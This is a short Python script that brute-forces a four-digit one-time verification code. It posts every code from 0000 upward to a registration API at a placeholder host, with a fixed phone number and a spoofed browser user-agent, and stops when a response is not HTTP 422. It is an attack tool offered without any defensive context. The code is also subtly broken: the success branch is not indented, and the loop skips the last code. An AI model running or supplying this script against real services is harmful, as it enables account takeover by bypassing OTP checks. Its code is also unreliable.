import requests

headers = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0',
    'Accept': 'application/json, text/plain, */*',
    'Content-Type': 'application/json',
    'Connection': 'keep-alive',
}

for code in range(9999):
    code_str = str(code).zfill(4)
    json_data = {
        'code': code_str,
        'cellphone': '09123456789',
    }

    response = requests.post('https://target.tld/api/v1/auth/register', headers=headers, json=json_data)

    if response.status_code != 422:
    print(f"[SUCCESS] Code: {code_str}")
    exit()